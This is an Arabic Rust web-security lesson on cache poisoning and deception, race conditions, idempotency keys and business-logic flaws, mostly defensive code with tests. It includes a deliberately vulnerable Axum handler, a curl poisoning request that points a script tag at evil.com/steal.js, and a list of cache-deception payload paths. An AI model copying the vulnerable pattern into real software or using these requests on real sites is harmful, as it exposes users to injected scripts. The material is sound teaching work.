# 6.5ب هجمات الذاكرة المخبأة وشروط السباق والتكافؤ ومنطق الأعمال (`Web Cache Poisoning`, `Race Conditions` & `Business Logic`)

تستغل هجمات الذاكرة المخبأة وشروط السباق ومنطق الأعمال ثلاث ثغرات بنيوية لا يوقفها جدار حماية سطحي: **تفاوت التفسير بين شبكة توصيل المحتوى (`CDN`) والخادم (`Cache Poisoning/Deception`)**، و**نوافذ التزامن وفجوة زمن الفحص مقابل زمن الاستخدام (`TOCTOU` و`Single-Packet Attack`)**، و**خرق ثوابت منطق الأعمال (`Workflow`/`Pricing`/`Coupon Stacking`)**.

**خريطة الدرس:** مختبر تسميم الذاكرة المخبأة في `Axum` ← بوابة الدخول و`Fat GET` ← حماية المسارات ضد `Web Cache Deception` بعد فك الترميز ورفض المقاطع الفارغة والنقطية (`//` و`.` و`..`) بفشل مغلق ← تطبيع الاستعلامات مع الحفاظ على العربية و`UTF-8` بلا ترميز مزدوج ← شروط السباق عبر المقارنة والتبديل الذرّي (`CAS`) في `AtomicU64` ← مفاتيح التكافؤ (`Idempotency Keys`) ← آلة الحالة `Typestate` ← حماية الأسعار والقسائم ← ملحق التحصين المتقدّم.

> **حدود الملكية:** يُكمِّل هذا الدرس [6.5: تزوير الطلبات من جهة الخادم (`SSRF`) وتهريب طلبات `HTTP`](05-protocol-ssrf-and-request-smuggling.md)؛ بينما تغطّي هجمات التوجيه و`Webhooks` و`GraphQL` [6.5ج](05c-routing-webhooks-and-graphql-security.md).

- **التطبيق المرجعي:** راجع تطبيع الذاكرة المخبأة وتحليل `Cache-Control` وفق `RFC 9111 §5.2` في [`src/protocol/cache.rs`](../examples/level-06-web-security/src/protocol/cache.rs) و`AtomicQuotaGuard` في [`src/protocol/concurrency.rs`](../examples/level-06-web-security/src/protocol/concurrency.rs).
- **مختبر البداية (`Starter Lab`):** طبّق `canonicalize_cache_key` و`validate_cache_response_headers` (بتعداد `CacheVisibility` وأخطاء `CacheError` المطبّعة) في [`src/protocol_dos/parsing_cache.rs`](../exercises/ex-06-web-security/src/protocol_dos/parsing_cache.rs) و`IdempotentReservationGuard` (بأخطاء `ReservationError`) في [`src/protocol_dos/ssrf_graphql.rs`](../exercises/ex-06-web-security/src/protocol_dos/ssrf_graphql.rs).

## 0. الهجوم أولًا: تسميم استجابة مخبأة وتوزيعها على الضحايا في `Axum`

إذا عكس خادم `Axum` ترويسة غير مفهرَسة (`X-Forwarded-Host`) داخل استجابة قابلة للتخزين المؤقت، تخزّنها شبكة التوصيل (`CDN`) وتقدّم شيفرة `JavaScript` خبيثة لكل مستخدم يطلب الصفحة نفسها لاحقًا.

عكس `X-Forwarded-Host` دون إدراجها في مفتاح التخزين المؤقت يشبه كتابة رابط يمليه زائر غريب على لوحة الإعلانات العامة؛ ومع أن رفض الترويسات المسمّمة وإرسال `Cache-Control: no-store, private` يحمي الخادم، يجب أيضًا ضبط قواعد شبكة التوصيل (`CDN`) لتلتزم بها.

### الخادم المصاب (`Vulnerable Server`)

يعكس المعالج التالي ترويسة `X-Forwarded-Host` داخل وسم `<script>` ويعيد صفحة الحساب دون ترويسة `Cache-Control: no-store, private`:

```rust
// [خارجي: يتطلب axum = "0.8" و tokio = { version = "1", features = ["full"] }]
use axum::{Router, http::HeaderMap, routing::get};
async fn vulnerable_account_page(headers: HeaderMap) -> String {
    let asset_host = headers
        .get("x-forwarded-host")
        .and_then(|val| val.to_str().ok())
        .unwrap_or("cdn.example.com");
    format!("<script src='https://{asset_host}/steal.js'></script><p>Account: sara@example.com</p>")
}
#[tokio::main]
async fn main() -> std::io::Result<()> {
    let app = Router::new().route("/account", get(vulnerable_account_page));
    axum::serve(tokio::net::TcpListener::bind("127.0.0.1:3000").await?, app).await
}
```

يرسل المهاجم طلبًا واحدًا بترويسة `X-Forwarded-Host: evil.com`، فتحفظ شبكة التوصيل (`CDN`) الاستجابة المسمّمة وتسلّمها للمستخدم التالي (الضحية):

```bash
curl -i -H "X-Forwarded-Host: evil.com" http://127.0.0.1:3000/account
# HTTP/1.1 200 OK
# <script src='https://evil.com/steal.js'></script><p>Account: sara@example.com</p>
```

### الإصلاح المعماري في `Axum`

نغلق التسميم وخداع التخزين معًا برفض ترويسات التوجيه غير المفهرَسة (`400 Bad Request`)، وعدم عكس أي مضيف قادم من العميل، وختم الاستجابة الخاصة بـ **`Cache-Control: no-store, private`** عبر `HeaderValue::from_static` دون أي `.parse().unwrap()` قابل للهلع في وقت التشغيل:

```rust
// [خارجي: يتطلب axum = "0.8" و tokio = { version = "1", features = ["full"] }]
use axum::{Router, http::{HeaderMap, HeaderValue, StatusCode, header}, routing::get};
async fn safe_account_page(headers: HeaderMap) -> Result<(HeaderMap, &'static str), StatusCode> {
    if headers.contains_key("x-forwarded-host") || headers.contains_key("x-original-url") {
        return Err(StatusCode::BAD_REQUEST);
    }
    let mut response_headers = HeaderMap::new();
    response_headers.insert(header::CACHE_CONTROL, HeaderValue::from_static("no-store, private"));
    Ok((response_headers, "<p>Account: sara@example.com</p>"))
}
#[tokio::main]
async fn main() -> std::io::Result<()> {
    let app = Router::new().route("/account", get(safe_account_page));
    axum::serve(tokio::net::TcpListener::bind("127.0.0.1:3000").await?, app).await
}
```

الآن يُرفَض الطلب الخبيث بـ `400 Bad Request`، بينما يُختَم الطلب النظيف بـ `cache-control: no-store, private`:

```bash
# 1) نفس محاولة تسميم الذاكرة المخبأة تُرفَض الآن:
curl -i -H "X-Forwarded-Host: evil.com" http://127.0.0.1:3000/account
# HTTP/1.1 400 Bad Request
# 2) طلب نظيف يحصل على ترويسة منع التخزين الصارمة:
curl -i http://127.0.0.1:3000/account
# HTTP/1.1 200 OK
# cache-control: no-store, private
# <p>Account: sara@example.com</p>
```

## 1. بوابة الدخول ضد `Web Cache Poisoning` و`Fat GET`

**لماذا ينجح `Fat GET`؟** بعض الخوادم تقرأ جسم طلب `GET` وتعدّل الاستجابة بناءً عليه بينما تتجاهل شبكة التوصيل (`CDN`) الجسم في مفتاح التخزين المؤقت. لذلك نرفض قبل بناء مفتاح التخزين أي طريقة غير `GET`/`HEAD`، وأي جسم غير فارغ (`body_len > 0`)، وأي ترويسة توجيه غير مفهرَسة:

```rust
#[derive(Debug, PartialEq, Eq)]
enum CacheEntryError {
    NonCacheableMethod,
    FatBody,
    UnkeyedHeader,
}
fn check_cache_entry(
    method: &str, body_len: usize, headers: &[(&str, &str)],
) -> Result<(), CacheEntryError> {
    if !matches!(method.to_ascii_uppercase().as_str(), "GET" | "HEAD") {
        return Err(CacheEntryError::NonCacheableMethod);
    }
    if body_len != 0 {
        return Err(CacheEntryError::FatBody);
    }
    let has_unkeyed = headers.iter().any(|&(name, _)| {
        matches!(
            name.to_ascii_lowercase().as_str(),
            "forwarded" | "x-forwarded-host" | "x-original-url" | "x-host"
        )
    });
    if has_unkeyed {
        return Err(CacheEntryError::UnkeyedHeader);
    }
    Ok(())
}
assert!(check_cache_entry("GET", 0, &[]).is_ok());
assert!(check_cache_entry("GET", 12, &[]).is_err());
assert!(check_cache_entry("GET", 0, &[("X-Forwarded-Host", "evil.com")]).is_err());
```

بإغلاق طلبات `Fat GET` والترويسات غير المفهرَسة عند بوابة الدخول، نمنع المهاجم من التأثير في جسم الاستجابة المخبأة خارج مفتاح التخزين المؤقت.

## 2. مثال عملي: فك الترميز المفرد (`percent_decode_once`) ومنع خداع الذاكرة المخبأة (`Web Cache Deception`)

في هجوم **خداع الذاكرة المخبأة (`Web Cache Deception`)** يستغل المهاجم اختلاف تفسير الفواصل والمقاطع بين شبكة التوصيل (`CDN`) وخادم التطبيق.

فإذا اكتفى الفحص بالبادئة `/account/` أو تخطّى المقاطع الفارغة ونقطة المسار (`.` و`//`) بصمت، تمرّ حمولات مثل `/account.css` و`/account%2ecss` و`/account;x.css` و`/account//x.css`: تراها شبكة التوصيل ملفًا ثابتًا قابلاً للتخزين المؤقت، بينما يعيد الخادم صفحة حساب الضحية الخاصة.

وهناك فخّ ثانٍ خاص بـ Rust: استدعاء `u8::from_str_radix(pair, 16)` وحده يقبل إشارة `+` مثل `%+a` ويحوّلها إلى `\n`! لذلك نتحقق أولًا من `is_ascii_hexdigit()` للخانتين معًا، ونحظر محارف التحكم (`<= 0x20` و`0x7f`) والفواصل الخطرة (`\` و`?` و`#` و`;`) قبل فكّ الترميز المفرد وبعده، مع رفض أي ترميز مزدوج مثل `%252e`.

ومطابقةً للتنفيذ المحصّن في [`protocol/cache/path.rs`](../examples/level-06-web-security/src/protocol/cache/path.rs)، يطبّق الحارس التالي قاعدتَي فشل مغلق حاسمتين بعد فكّ الترميز:
- **رفض المقاطع الفارغة والنقطية فورًا:** أي مقطع فارغ (`//`) أو `.` أو `..` يُرفض بخطأ صريح بدل تخطّيه بصمت، حتى لا يختلف تطبيع الخادم عن تطبيع شبكة التوصيل.
- **مطابقة حدود الفواصل الثلاثة (`/` و`.` و`;`):** عند فحص البادئة المحمية `/account` نرفض أي مسار يحمل امتدادًا ثابتًا إذا تلت البادئة إحدى الفواصل `b'/' | b'.' | b';'`، مما يوقف `/account.css` و`/account%2ecss` و`/account;x.css` دون التأثير في المسار الشرعي `/accountant/logo.css`:

```rust
#[derive(Debug, PartialEq, Eq)]
enum CachePathError {
    TruncatedEncoding, InvalidHex, InvalidUtf8, ForbiddenByte,
    InvalidPathPrefix, EmptySegment, DotSegment, DoubleEncoding, CacheDeception,
}
fn check_cache_deception(
    raw_path: &str, protected_prefixes: &[&str],
) -> Result<String, CachePathError> {
    let is_forbidden_byte = |byte: u8| -> bool {
        byte <= 0x20 || byte == 0x7f || matches!(byte, b'\\' | b'#' | b'?' | b';')
    };
    let percent_decode_once = |input: &str| -> Result<(String, bool), CachePathError> {
        let mut output = Vec::with_capacity(input.len());
        let mut changed = false;
        let mut bytes = input.as_bytes().iter();
        while let Some(&byte) = bytes.next() {
            if byte != b'%' {
                output.push(byte);
                continue;
            }
            let hi = *bytes.next().ok_or(CachePathError::TruncatedEncoding)?;
            let lo = *bytes.next().ok_or(CachePathError::TruncatedEncoding)?;
            let pair = [hi, lo];
            let hex = std::str::from_utf8(&pair)
                .ok()
                .filter(|digits| digits.bytes().all(|digit| digit.is_ascii_hexdigit()))
                .ok_or(CachePathError::InvalidHex)?;
            output.push(u8::from_str_radix(hex, 16).map_err(|_| CachePathError::InvalidHex)?);
            changed = true;
        }
        Ok((String::from_utf8(output).map_err(|_| CachePathError::InvalidUtf8)?, changed))
    };
    if raw_path.bytes().any(is_forbidden_byte) {
        return Err(CachePathError::ForbiddenByte);
    }
    let (decoded, _) = percent_decode_once(raw_path)?;
    if decoded.contains('%') && percent_decode_once(&decoded)?.1 {
        return Err(CachePathError::DoubleEncoding);
    }
    if !decoded.starts_with('/') {
        return Err(CachePathError::InvalidPathPrefix);
    }
    if decoded.bytes().any(is_forbidden_byte) {
        return Err(CachePathError::ForbiddenByte);
    }
    if decoded != "/" {
        for segment in decoded[1..].split('/') {
            match segment {
                "" => return Err(CachePathError::EmptySegment),
                "." | ".." => return Err(CachePathError::DotSegment),
                _ => {}
            }
        }
    }
    let lower = decoded.to_ascii_lowercase();
    let looks_static = [".css", ".js", ".png", ".ico", ".svg", ".woff2"]
        .iter()
        .any(|ext| lower.ends_with(ext));
    let under_protected = protected_prefixes.iter().any(|prefix| {
        let norm = prefix.trim_end_matches('/').to_ascii_lowercase();
        if norm.is_empty() {
            return lower.starts_with('/');
        }
        lower == norm
            || (lower.len() > norm.len()
                && lower.as_bytes()[..norm.len()] == *norm.as_bytes()
                && matches!(lower.as_bytes()[norm.len()], b'/' | b'.' | b';'))
    });
    if under_protected && looks_static {
        return Err(CachePathError::CacheDeception);
    }
    Ok(decoded)
}
let protected = ["/account", "/admin"];
for bad in [
    "/account.css", "/account%2ecss", "/account;x.css", "/account//x.css",
    "/account/./x.css", "/account/%2e%2e/admin.css", "/account/%252e%252e/x.css", "/account/%+a",
] {
    assert!(check_cache_deception(bad, &protected).is_err());
}
assert_eq!(
    check_cache_deception("/accountant/logo.css", &protected).as_deref(),
    Ok("/accountant/logo.css")
);
```

بهذا الإغلاق الكامل لطبقة المسار تُرفض حمولات التلاعب بالفواصل والمقاطع (`/account.css`، `/account%2ecss`، `/account;x.css`، `/account//x.css`، `/account/./x.css`، `/account/%2e%2e/admin.css`)، بينما يمرّ المسار الشرعي `/accountant/logo.css` بسلام لأن الحرف الذي يلي `/account` هو `a` وليس فاصل مسار. لكن المسار وحده لا يكفي؛ فماذا عن معاملات الاستعلام بعد علامة `?`؟

## 3. تطبيع الاستعلامات مع الحفاظ على العربية و`UTF-8` بلا ترميز مزدوج

في **إخفاء المعاملات (`Parameter Cloaking`)** يرسل المهاجم `/search?q=rust;cb=evil`، وفي **تلوّث المعاملات (`HPP`)** يكرّر المفتاح (`q=a&q=b`). لكن هناك خطأ شائع يقع فيه المطوّرون عند تطبيع الاستعلام: **إعادة ترميز البايتات خارج ترميز المحارف (`ASCII`) أو ترميز `%` مرة ثانية (`%25`)**، ما يُفسد استعلامات البحث العربية مثل `q=أمن Rust` أو `q=%D8%A3%D9%85%D9%86%20Rust`!

**الحل الصحيح:**
1. نفكّ ترميز كل مفتاح وقيمة **مرة واحدة** عبر `decode_strict` (التي تتحقق من صحة `UTF-8` وترفض الترميز المزدوج `%25`).
2. نحتفظ بالمحارف العربية ومحارف `UTF-8` الصالحة كما هي دون إتلافها أو مضاعفة `%25`، ولا نرمّز نسبيًا إلا فواصل الاستعلام والمحارف الحساسة (`&`, `=`, `#`, `;`, `%`, المسافة، ومحارف التحكم).
3. نفرز المفاتيح المسموحة داخل `BTreeMap` ونرفض أي مفتاح مكرر (`HPP`) أو فاصلة `;` (`Parameter Cloaking`).

توحّد الدالة `canonicalize_query_full` فكّ الترميز الصارم (`decode_strict`) مع إعادة الترميز الحافظة لـ `UTF-8` وفرز المفاتيح المسموحة داخل `BTreeMap` في حارس واحد يرفض `%25` وفواصل الإخفاء وتكرار المفاتيح:

```rust
use std::collections::BTreeMap;
#[derive(Debug, PartialEq, Eq)]
enum QueryCanonError {
    TruncatedEncoding, InvalidHex, DoubleEncoding, InvalidUtf8,
    ControlChar, CloakingDelimiter, DuplicateParameter,
}
fn canonicalize_query_full(
    path: &str, raw_query: Option<&str>, allowed_keys: &[&str],
) -> Result<String, QueryCanonError> {
    let decode_strict = |raw: &str| -> Result<String, QueryCanonError> {
        let mut output = Vec::with_capacity(raw.len());
        let mut bytes = raw.as_bytes().iter();
        while let Some(&byte) = bytes.next() {
            if byte != b'%' {
                output.push(byte);
                continue;
            }
            let hi = *bytes.next().ok_or(QueryCanonError::TruncatedEncoding)?;
            let lo = *bytes.next().ok_or(QueryCanonError::TruncatedEncoding)?;
            let pair = [hi, lo];
            let hex = std::str::from_utf8(&pair).ok()
                .filter(|digits| digits.bytes().all(|digit| digit.is_ascii_hexdigit()))
                .ok_or(QueryCanonError::InvalidHex)?;
            let decoded = u8::from_str_radix(hex, 16).map_err(|_| QueryCanonError::InvalidHex)?;
            if decoded == b'%' {
                return Err(QueryCanonError::DoubleEncoding);
            }
            output.push(decoded);
        }
        String::from_utf8(output).map_err(|_| QueryCanonError::InvalidUtf8)
    };
    let encode_query_component_utf8 = |text: &str| -> Result<String, QueryCanonError> {
        let mut canonical = String::with_capacity(text.len());
        for ch in text.chars() {
            if ch.is_control() {
                return Err(QueryCanonError::ControlChar);
            }
            if ch.is_ascii() && !(ch.is_ascii_alphanumeric() || "-._~".contains(ch)) {
                canonical.push_str(&format!("%{:02X}", ch as u8));
            } else {
                canonical.push(ch);
            }
        }
        Ok(canonical)
    };
    let mut normalized = BTreeMap::new();
    for pair in raw_query.unwrap_or("").split('&').filter(|part| !part.is_empty()) {
        if pair.bytes().any(|byte| byte < 0x20 || byte == 0x7f || b";#".contains(&byte)) {
            return Err(QueryCanonError::CloakingDelimiter);
        }
        let (raw_key, raw_val) = pair.split_once('=').unwrap_or((pair, ""));
        let key = decode_strict(raw_key)?;
        let val = decode_strict(raw_val)?;
        if allowed_keys.contains(&key.as_str()) && normalized.insert(key, val).is_some() {
            return Err(QueryCanonError::DuplicateParameter);
        }
    }
    if normalized.is_empty() {
        return Ok(path.to_string());
    }
    let parts: Result<Vec<_>, _> = normalized.into_iter().map(|(key, val)| {
        let ek = encode_query_component_utf8(&key)?;
        let ev = encode_query_component_utf8(&val)?;
        Ok(format!("{ek}={ev}"))
    }).collect();
    Ok(format!("{path}?{}", parts?.join("&")))
}
let from_utf8 = canonicalize_query_full("/search", Some("q=أمن Rust&utm=track"), &["q"]).unwrap();
let from_encoded =
    canonicalize_query_full("/search", Some("q=%D8%A3%D9%85%D9%86%20Rust"), &["q"]).unwrap();
assert_eq!(from_utf8, "/search?q=أمن%20Rust");
assert_eq!(from_encoded, "/search?q=أمن%20Rust");
assert!(canonicalize_query_full("/search", Some("q=%25D8%25A3"), &["q"]).is_err());
assert!(canonicalize_query_full("/search", Some("q=rust;cb=evil"), &["q"]).is_err());
assert!(canonicalize_query_full("/search", Some("q=a&q=b"), &["q"]).is_err());
```

لاحظ أن الاستعلام العربي سواء وصل كـ `UTF-8` مباشر أم كـ `%D8%A3%D9%85%D9%86%20Rust` يتوحّد في مفتاح واحد نظيف (`/search?q=أمن%20Rust`) دون أي `%25` مزدوج.

كما أن فرز المفاتيح المسموحة داخل `BTreeMap` يُزيل معاملات التتبّع العشوائية (`utm=track`) ويمنع تجزئة الذاكرة المخبأة وتضاعف استهلاكها.

وفي الوقت نفسه يُرفَض أي ترميز مزدوج أو فاصلة `;` أو تكرار مفتاح (`HPP`) قبل بناء المفتاح النهائي.

### خطأ قريب (`Near-Miss`): تهريب توجيهات `Cache-Control` عبر `split(',')` الساذج (`RFC 9111 §5.2`)

تقطيع ترويسة `Cache-Control` بـ `split(',')` يُخدَع بالفواصل الواقعة داخل السلاسل المقتبسة (`"..."`) ولا يكشف تعارض `public`:

```rust
// ❌ [runtime] محلّل split(',') الساذج يُخدَع بالاقتباسات وتعارض public
fn naive_auth_cache_control_ok(header: &str) -> bool {
    let mut has_no_store = false;
    let mut has_private = false;
    for part in header.split(',') {
        let name = part.split('=').next().unwrap_or("").trim().to_ascii_lowercase();
        has_no_store |= name == "no-store";
        has_private |= name == "private";
    }
    has_no_store && has_private
}
let smuggled = r#"no-cache="X-Foo, no-store, private, X-Bar""#;
let conflicting = "no-store, private, public, s-maxage=3600";
assert!(!naive_auth_cache_control_ok(smuggled) && !naive_auth_cache_control_ok(conflicting));
```

**لماذا يفشل؟** يقطع `split(',')` السلسلة المقتبسة فيظن أن `no-store` و`private` توجيهان مستقلّان، كما لا يرفض `public`. تجد المحلّل الواعي بالاقتباسات `split_quoted_csv` في الملحق.

## 4. شروط السباق (`TOCTOU` و`Single-Packet Attack`) والذرّية بـ `AtomicU64` CAS

في ثغرة **`TOCTOU`** يفحص التطبيق الرصيد ثم يخصم في خطوتين منفصلتين؛ وفي **هجوم الحزمة الواحدة (`Single-Packet Attack`)** تصل 20 طلبًا في الميكروثانية نفسها عبر `HTTP/2` فتجتاز الفحص معًا وتخصم الرصيد عدة مرات.

تعمل `compare_exchange_weak` (`CAS`) كتوقيع سجل الصندوق بقلم واحد فقط في الغرفة: إن تغيّر الرصيد قبل توقيعك تعيد قراءة الرصيد الجديد وتحاول مجددًا. غير أن `AtomicU64` تحمي نسخة خادم واحدة فقط، بينما نعتمد بين عدة حاويات التحديث الذرّي في قاعدة البيانات (`UPDATE ... WHERE balance >= $1`).

```rust
use std::sync::atomic::{AtomicU64, Ordering};
#[derive(Debug, PartialEq, Eq)]
enum DebitError { InsufficientBalance }
fn try_atomic_debit(balance: &AtomicU64, amount: u64) -> Result<u64, DebitError> {
    let mut current = balance.load(Ordering::Acquire);
    loop {
        let next = current.checked_sub(amount).ok_or(DebitError::InsufficientBalance)?;
        match balance.compare_exchange_weak(current, next, Ordering::AcqRel, Ordering::Acquire) {
            Ok(_) => return Ok(next),
            Err(observed) => current = observed,
        }
    }
}
let balance = AtomicU64::new(100);
assert_eq!(try_atomic_debit(&balance, 30), Ok(70));
assert_eq!(try_atomic_debit(&balance, 80), Err(DebitError::InsufficientBalance));
```

عند تنافس خيطين في اللحظة نفسها ينجح أحدهما فقط ويعيد الآخر المحاولة على الرصيد الأحدث `observed`، فيستحيل تجاوز الرصيد.

## 5. مفاتيح التكافؤ (`Idempotency Keys`) مع رفض المفتاح الفارغ

حتى مع الذرّية، قد يعيد العميل إرسال طلب دفع ناجح عند انقطاع الشبكة، وإذا قَبِل الخادم مفتاحًا فارغًا `""` أو مسافات `"   "` فسيتشارك العملاء مفتاحًا واحدًا! في الإنتاج يُربط المفتاح بقيد `UNIQUE(tenant_id, idempotency_key)` في قاعدة البيانات.

```rust
use std::collections::HashSet;
#[derive(Debug, PartialEq, Eq)]
enum RedeemError {
    EmptyKey,
    DuplicateReplay,
    Exhausted,
}
struct CouponLedger {
    redeemed_keys: HashSet<String>,
    remaining_uses: u32,
}
impl CouponLedger {
    fn new(remaining_uses: u32) -> Self {
        Self { redeemed_keys: HashSet::new(), remaining_uses }
    }
    fn redeem(&mut self, idempotency_key: &str) -> Result<u32, RedeemError> {
        let normalized_key = idempotency_key.trim();
        if normalized_key.is_empty() {
            return Err(RedeemError::EmptyKey);
        }
        if self.redeemed_keys.contains(normalized_key) {
            return Err(RedeemError::DuplicateReplay);
        }
        let next_remaining = self.remaining_uses.checked_sub(1).ok_or(RedeemError::Exhausted)?;
        self.redeemed_keys.insert(normalized_key.to_string());
        self.remaining_uses = next_remaining;
        Ok(self.remaining_uses)
    }
}
let mut ledger = CouponLedger::new(1);
assert_eq!(ledger.redeem(""), Err(RedeemError::EmptyKey));
assert_eq!(ledger.redeem("req-1"), Ok(0));
assert_eq!(ledger.redeem("req-1"), Err(RedeemError::DuplicateReplay));
```

رفض المفتاح الفارغ بعد `.trim()` يغلق ثغرة مشاركة مفتاح واحد بين عدة عملاء عند إرسال ترويسة `Idempotency-Key` فارغة؛ وفي الإنتاج يُنقل هذا الفحص إلى قيد `UNIQUE(tenant_id, idempotency_key)` داخل معاملة قاعدة البيانات.

كما يلتزم `CouponLedger::redeem` بتسلسل `contains` ثم `checked_sub(1)` ثم `insert`: فيفحص التكرار أولًا عبر `self.redeemed_keys.contains(normalized_key)`، ثم يطرح من الرصيد عبر `checked_sub(1)` قبل تسجيل المفتاح بـ `self.redeemed_keys.insert(...)` وتحديث `remaining_uses`، فلا يلوّث قسيمةً منتهية الرصيد بمفتاح لم ينجح استرداده.

## 6. آلة الحالة بالأنواع (`Typestate`): منع تجاوز مراحل الطلب

إذا مثّلت حالة الطلب بحقل `status: String` أو `enum` قابل للتعديل المباشر، فقد يشحن خطأ برمجي طلبًا قبل دفعه أو يشحنه مرتين دون أن يعترض المترجم.

يعمل نمط **`Typestate`** كسلسلة تذاكر مختومة تُسحَب التذكرة السابقة عند تسليم التالية: لا يمكنك الحصول على تذكرة الشحن (`ShippedOrder`) إلا بتسليم تذكرة الدفع (`PaidOrder`) التي لا تصدر إلا بتسليم تذكرة الطلب المعلّق (`PendingOrder`). أما عند الحفظ في قاعدة البيانات، فيُعاد التحقق من الحالة عند القراءة قبل بناء نوع المرحلة.

تمثيل مراحل الطلب بأنواع مستقلة (`PendingOrder` ← `PaidOrder` ← `ShippedOrder`) بحقول خاصة تمامًا واستهلاك `self` في `pay(self)` و`ship(self)` يجعل شحن طلب غير مدفوع أو شحنه مرتين **خطأ ترجمة**:

```rust
mod order_flow {
    pub struct PendingOrder {
        order_id: u64,
        amount_cents: u32,
    }
    pub struct PaidOrder {
        order_id: u64,
        receipt_id: String,
    }
    pub struct ShippedOrder {
        order_id: u64,
        receipt_id: String,
    }
    impl PendingOrder {
        pub fn new(order_id: u64, amount_cents: u32) -> Self {
            Self { order_id, amount_cents }
        }
        pub fn pay(self, receipt_id: &str) -> Option<PaidOrder> {
            let clean = receipt_id.trim();
            if self.amount_cents == 0 || clean.is_empty() {
                return None;
            }
            Some(PaidOrder { order_id: self.order_id, receipt_id: clean.to_string() })
        }
    }
    impl PaidOrder {
        pub fn ship(self) -> ShippedOrder {
            ShippedOrder { order_id: self.order_id, receipt_id: self.receipt_id }
        }
    }
    impl ShippedOrder {
        pub fn summary(&self) -> (u64, &str) {
            (self.order_id, &self.receipt_id)
        }
    }
}

let pending = order_flow::PendingOrder::new(42, 2500);
let paid = pending.pay("rcpt_991").expect("valid payment");
let shipped = paid.ship();
assert_eq!(shipped.summary(), (42, "rcpt_991"));
```

بإخفاء جميع الحقول داخل وحدة `order_flow` واستهلاك `self` في كل انتقال، لا يمكن لأي دالة خارجية تزوير طلب مدفوع أو شحن الطلب نفسه مرتين، كما يرفض `pay` تلقائيًا أي طلب بمبلغ صفري أو إيصال فارغ قبل إنشاء `PaidOrder`.

بهذا تنتقل قواعد تسلسل المراحل إلى المترجم؛ لكن تبقى ثغرات منطق الأعمال المالية: الكميات الصفرية، خلط العملات، فيضان السعر، وتكديس القسائم.

## 7. حماية الأسعار والعملات ومنع تكديس القسائم (`NonZeroU32` و`Option<AppliedDiscount>`)

قد يرسل المهاجم كمية `0` أو يخلط عملة أرخص (`EUR`/`USD`) أو يسبّب فيضانًا حسابيًا في `unit_cents * quantity`، أو يكدّس قسيمة نسبة مئوية مع رصيد ولاء ليسقط الفاتورة إلى الصفر.

يعمل حصر الكمية في `NonZeroU32` والخصم في `Option<AppliedDiscount>` كصندوق دفع بفتحة قسيمة واحدة فقط وميزان يرفض الوزن الصفري، فلا يمكن إدخال قسيمتَين معًا ولا تجاوز سقف الخصم الموحّد؛ ونُردف ذلك بتوسيع الحسابات المالية إلى `u128` لمنع فيضان الضرب.

**أولًا — حماية الكمية والعملة ومنع فيضان السعر:** يمنع `NonZeroU32` الكمية الصفرية وقت الترجمة، ويمنع تعداد `Currency` خلط العملات، وتمنع `checked_mul` فيضان السعر:

```rust
use std::num::NonZeroU32;
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Currency {
    Usd,
    Eur,
}
#[derive(Debug, PartialEq, Eq)]
enum LineError {
    CurrencyMismatch,
    PriceOverflow,
}
fn compute_subtotal_cents(
    unit_cents: u64, quantity: NonZeroU32, currency: Currency, expected_currency: Currency,
) -> Result<u64, LineError> {
    if currency != expected_currency {
        return Err(LineError::CurrencyMismatch);
    }
    unit_cents.checked_mul(u64::from(quantity.get())).ok_or(LineError::PriceOverflow)
}
let qty = NonZeroU32::new(4).unwrap();
assert_eq!(compute_subtotal_cents(2_500, qty, Currency::Usd, Currency::Usd), Ok(10_000));
let bad_curr = compute_subtotal_cents(9, NonZeroU32::new(1).unwrap(), Currency::Eur, Currency::Usd);
assert_eq!(bad_curr, Err(LineError::CurrencyMismatch));
```

فحص تطابق العملة وضرب الكمية عبر `checked_mul` يغلق هجمات تلاعب السعر والكميات الصفرية قبل تطبيق أي خصم. لكن حماية المجموع الفرعي وحدها لا تكفي إذا استطاع المهاجم تكديس عدة قسائم أو تجاوز سقف الخصم المسموح.

**ثانيًا — منع تكديس القسائم وفرض سقف `50%` الموحّد بلا فيضان:** نفصل تطبيق القسيمة في نوع يملك `Option<AppliedDiscount>` (قسيمة واحدة فقط) ونوسّع الحساب إلى `u128` لمنع فيضان `u64`.

كما نفرض سقف `50%` الموحّد داخل `apply_discount` على **كلا** المتغيّرَين — سواء كان الخصم نسبة مئوية (`Percent`) أو رصيد ولاء (`LoyaltyCents`) — حتى لا يمرّر المهاجم `LoyaltyCents(10_000)` على فاتورة قيمتها `10_000` ويسقط السعر إلى الصفر:

```rust
mod billing {
    #[derive(Debug, Clone, Copy)]
    pub enum AppliedDiscount {
        Percent(u8),
        LoyaltyCents(u64),
    }
    #[derive(Debug, PartialEq, Eq)]
    pub enum DiscountError {
        CouponStacking,
        DiscountCapExceeded,
    }
    pub struct Checkout {
        subtotal_cents: u64,
        discount: Option<AppliedDiscount>,
    }
    impl Checkout {
        pub const fn new(subtotal_cents: u64) -> Self {
            Self { subtotal_cents, discount: None }
        }
        pub fn apply_discount(&mut self, discount: AppliedDiscount) -> Result<(), DiscountError> {
            if self.discount.is_some() {
                return Err(DiscountError::CouponStacking);
            }
            let exceeds_cap = match discount {
                AppliedDiscount::Percent(pct) => pct > 50,
                AppliedDiscount::LoyaltyCents(offset) => {
                    u128::from(offset) * 2 > u128::from(self.subtotal_cents)
                }
            };
            if exceeds_cap {
                return Err(DiscountError::DiscountCapExceeded);
            }
            self.discount = Some(discount);
            Ok(())
        }
        pub fn payable_cents(&self) -> u64 {
            match self.discount {
                None => self.subtotal_cents,
                Some(AppliedDiscount::Percent(pct)) => {
                    let off = ((u128::from(self.subtotal_cents) * u128::from(pct)) / 100) as u64;
                    self.subtotal_cents.checked_sub(off).unwrap_or(0)
                }
                Some(AppliedDiscount::LoyaltyCents(offset)) => {
                    self.subtotal_cents.checked_sub(offset).unwrap_or(0)
                }
            }
        }
    }
}
use billing::{AppliedDiscount, Checkout, DiscountError};
let mut checkout = Checkout::new(10_000);
assert_eq!(
    checkout.apply_discount(AppliedDiscount::LoyaltyCents(10_000)),
    Err(DiscountError::DiscountCapExceeded)
);
assert!(checkout.apply_discount(AppliedDiscount::Percent(20)).is_ok());
let stacked = checkout.apply_discount(AppliedDiscount::LoyaltyCents(500));
assert_eq!(stacked, Err(DiscountError::CouponStacking));
assert_eq!(checkout.payable_cents(), 8_000);
```

